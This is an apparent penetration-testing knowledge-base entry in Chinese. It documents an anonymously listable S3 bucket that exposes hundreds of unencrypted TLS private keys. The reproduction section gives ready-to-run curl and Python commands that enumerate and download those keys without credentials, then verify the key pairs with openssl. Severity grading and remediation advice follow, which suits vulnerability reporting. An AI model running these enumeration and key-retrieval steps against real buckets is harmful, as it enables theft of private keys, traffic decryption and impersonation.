# 共享 S3 桶 `siteadmincertificate/` 目录匿名泄露 TLS 私钥与证书

> 依赖同桶的匿名 ListBucket 根因，先用 kb `s3-anon-listbucket-allusers-acl-471-tenant-dir-enum`（id 1324）定性；本条是其"高价值对象 → PKI 影响"的深化与定级方法。

## 目标形态（本环境实测）
- 桶：`<bucket>`（ap-east-1），多租户 dev/静态资源共享桶
- 前置：`test-public-1.<cdn-domain>`（CloudFront，`server: AmazonS3`、`x-cache`/`x-amz-cf-pop` 可见）
- 目录结构：`siteadmincertificate/companyNNNNNN/<domain>.key` 与 `<domain>.crt`，同一品牌在多租户目录下被复制多份
- 规模：前缀清单 200，`<Name>=<bucket>`，**227 个 `.key` + 361 个 `.crt`**，全部零凭据可 GET
  - 其中一个品牌根域 `*.key` 有 113 份副本，另一个 28 份、再一个 8 份，另有多个客户域
- 形态：`.key` 为 PEM **PKCS#8 未加密**私钥（`-----BEGIN PRIVATE KEY-----`），1705~1709 字节，RSA 2048
- 桶端对象为 SSE-S3（`x-amz-server-side-encryption: AES256`）+ `x-amz-meta-change-cc: 2023-08-18T10:24:03+08:00`，说明是 2023-08 一次批量同步/迁移留下的历史证书仓库

## 复现（零凭据，curl 必须 `--noproxy '*'`）

```bash
B=https://test-public-1.<cdn-domain>

# 1) 定性：前缀是否匿名可列
curl -sS --noproxy '*' -o keys1.xml -w '%{http_code} %{size_download}\n' \
  "$B/?list-type=2&prefix=siteadmincertificate/&max-keys=1000"
# 200 + <ListBucketResult> + <Key>siteadmincertificate/companyNNNNNN/<domain>.key</Key> ⇒ 命中

# 2) 全量枚举（跟 NextContinuationToken，统计 .key/.crt，剔除 Size=0 空占位）
python3 - <<'PY'
import urllib.request, urllib.parse, re
B="https://test-public-1.<cdn-domain>"
tok=None; keys=[]
while True:
    u=f"{B}/?list-type=2&prefix=siteadmincertificate/&max-keys=1000"
    if tok: u+="&continuation-token="+urllib.parse.quote(tok)
    x=urllib.request.urlopen(u, timeout=30).read().decode()
    keys+=re.findall(r"<Key>([^<]+)</Key>", x)
    m=re.search(r"<NextContinuationToken>([^<]+)</NextContinuationToken>", x)
    if m and "<IsTruncated>true</IsTruncated>" in x: tok=m.group(1)
    else: break
print("total", len(keys), ".key", sum(k.endswith(".key") for k in keys),
      ".crt", sum(k.endswith(".crt") for k in keys))
PY

# 3) 取一份私钥
curl -sS --noproxy '*' -o k.pem \
  "$B/siteadmincertificate/company012647/<brand>.key"
head -1 k.pem
#   -----BEGIN PRIVATE KEY-----          ⇒ PKCS#8 未加密（本环境此形态）
#   -----BEGIN RSA PRIVATE KEY-----      ⇒ PKCS#1 未加密
#   -----BEGIN ENCRYPTED PRIVATE KEY-----⇒ 有口令，改走 kb 917 的离线还原
openssl pkey -in k.pem -noout -text >/dev/null && echo VALID_KEY
openssl pkey -in k.pem -pubout -outform DER | openssl dgst -sha256

# 4) 取桶内配套证书
curl -sS --noproxy '*' -o c.crt \
  "$B/siteadmincertificate/company018428/<brand>.crt"
openssl x509 -in c.crt -noout -subject -issuer -dates
# 实测：subject=CN=<brand 根域>, issuer=GoDaddy Secure Certificate Authority - G2,
#       notBefore=Aug 17 2021, notAfter=Aug 17 2022

# 5) 公钥哈希配对（定真伪的关键）
openssl x509 -in c.crt -pubkey -noout | openssl pkey -pubin -outform DER | openssl dgst -sha256
# 实测两值均为 SHA2-256(stdin)= b3a35c7c2f96213c8893b03153ee15cc4ab0b0c50bf3eaf148be48400d4831df
# ⇒ 桶内私钥与该品牌证书确为同一密钥对（真实根域私钥，不是占位样例）

# 6) 影响边界：线上现用证书是否同一密钥
openssl s_client -connect web-<code>.<brand>:443 -servername web-<code>.<brand> </dev/null 2>/dev/null \
  | openssl x509 -pubkey -noout | openssl pkey -pubin -outform DER | openssl dgst -sha256
# 实测线上（2026-10-09~2027-01-07）公钥 sha256 = 21fd3dfa7709c99b… ≠ b3a35c7c…
# ⇒ 线上未复用该历史密钥：属于历史私钥材料泄露，不是当前密钥泄露
```

## 判据

| 现象 | 结论 |
|---|---|
| `?list-type=2&prefix=siteadmincertificate/` → 200 `<ListBucketResult>` | 私钥目录匿名可枚举 |
| `.key` 首行 `BEGIN PRIVATE KEY` / `BEGIN RSA PRIVATE KEY` | 未加密私钥，直接可用 |
| `.key` + `.crt` 公钥 DER SHA256 相同 | 同一密钥对，真实私钥（可写进报告的最高证据） |
| 线上 443 叶证书公钥哈希与私钥一致 | **现行**密钥泄露 → critical，走应急轮换 |
| 线上公钥哈希不同 | 历史密钥泄露 → high（可解有效期历史流量；他处若未轮换可仿冒） |
| 只有 `.crt` 或 `.crt` 全为 0 字节/空 ETag | 仅证书枚举（资产地图），无解密价值，降为 medium |
| `Size=0` + ETag `d41d8cd9…`（空文件 md5） | 占位文件，统计时必须剔除 |

## 影响

1. **历史 TLS 流量解密**：证书有效期内的抓包（含被动归档流量）可用该私钥解开；若该证书曾用于非 PFS 套件更直接。
2. **仿冒/中间人**：私钥若仍部署在同族其它（未轮换的）节点或测试环境，可对相应域名做证书仿冒；本环境仅验证线上主站已轮换，未对任何主机做渗透性 TLS 操作。
3. **资产地图**：361 张证书给出内部/历史域名、签发者、证书有效期与组织信息，可直接扩面。
4. **多租户横向**：227 个私钥覆盖多个客户品牌根域，问题不止单一站点。

## 处置建议（写报告时带上）
- 立即把 `siteadmincertificate/` 前缀从桶策略中移除（Block Public Access + 移除 AllUsers READ/READ_ACP）；
- 对清单内每个未过期的域名做密钥轮换与证书重签，检查同族节点/测试环境是否仍在用这些历史密钥；
- 关闭 CDN 前置对该前缀的缓存并 purge（本次对象 `cache-control: max-age=86400`，CDN 边缘可能仍留存副本）；
- 审计该桶 2023-08 的批量同步来源（`x-amz-meta-change-cc`），确认是否有其它同类"证书仓库"前缀。

## 失败与常见误判
- 200 但正文是代理拦截页/HTML → 没加 `--noproxy '*'`（本类第一误报源）。
- CloudFront 缓存 403/404 → 换前置域名（同桶常有多套 `test-public-*`）或加 `&r=<rand>`。
- 同名品牌在多个 `companyNNNNNN/` 下重复 → 按 `.key` 的 ETag/sha256 去重后才是唯一密钥数，报告里两个数字都给（副本数 / 唯一数）。
- 目录里 `.crt` 数量远大于 `.key` → 证书是多年份历史合集，私钥只有部分年份，配对要逐个试而不是假设同名同目录即配套。
- 不要试图匿名 PUT 验证可写：本桶 403 AccessDenied，只读边界。